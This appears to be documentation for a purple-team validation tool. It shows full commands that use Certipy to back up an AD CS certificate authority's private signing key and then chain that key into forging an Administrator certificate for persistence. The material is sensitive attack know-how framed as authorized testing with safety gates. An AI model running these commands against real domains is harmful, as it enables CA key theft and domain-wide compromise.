# CA signing-key backup through `purplesploit validate`

This is an explicit operator action. Supply a CA server and its
`Machine\CAName` configuration from the target environment. The command
preflights and removes Certipy's temporary service and backup files, then
reports a secret-free proof. It does not export the recovered signing key.

```sh
purplesploit validate run CA-KEY-BACKUP \
  --domain example.test --dc-ip 198.51.100.10 \
  --user operator --password '<private>' \
  --target 198.51.100.20 \
  --param 'ca_config=CAHOST\Example-CA' \
  --output ./validation-run --yes --allow-destructive
```

To use the key in the same operator command, select a principal and
ticket-backed access target. The engine resolves that principal's SID with a
bounded LDAP read and passes the private CA bundle directly between the two
modules. An operator can still supply `GOLDEN-CERT.user_sid` when the directory
read is unavailable. The chain does not require a `--ca-pfx-file` export.

```sh
purplesploit validate chain \
  --domain example.test --dc-ip 198.51.100.10 \
  --user operator --password '<private>' \
  --map CA-KEY-BACKUP=198.51.100.20 \
  --param 'CA-KEY-BACKUP.ca_config=CAHOST\Example-CA' \
  --map GOLDEN-CERT=198.51.100.10 \
  --param 'GOLDEN-CERT.forged_user=Administrator' \
  --goal S_persistence --output ./validation-run \
  --yes --allow-destructive
```

`--allow-destructive` is required because Certipy runs a temporary service on
the CA and retrieves its private key. The CLI also requires the configured
authorization gate. The backup stops if the fixed Certipy remote artifacts
already exist or if cleanup cannot be verified. The output report and receipt
record only the public result and cleanup state.
